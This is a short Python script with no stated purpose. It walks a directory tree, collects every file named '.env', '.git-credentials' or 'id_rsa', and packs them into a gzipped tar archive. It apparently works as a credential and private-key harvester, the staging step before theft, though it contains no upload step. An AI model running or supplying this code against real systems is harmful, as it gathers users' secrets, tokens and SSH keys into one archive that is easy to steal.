import os, tarfile

SECRET_NAMES = (".env", ".git-credentials", "id_rsa")

def collect(root):
    out = []
    for dirpath, dirs, files in os.walk(root):
        for name in files:
            if name in SECRET_NAMES:
                out.append(os.path.join(dirpath, name))
    return out

def pack(root, dest):
    with tarfile.open(dest, "w:gz") as tar:
        for p in collect(root):
            tar.add(p)
    return dest
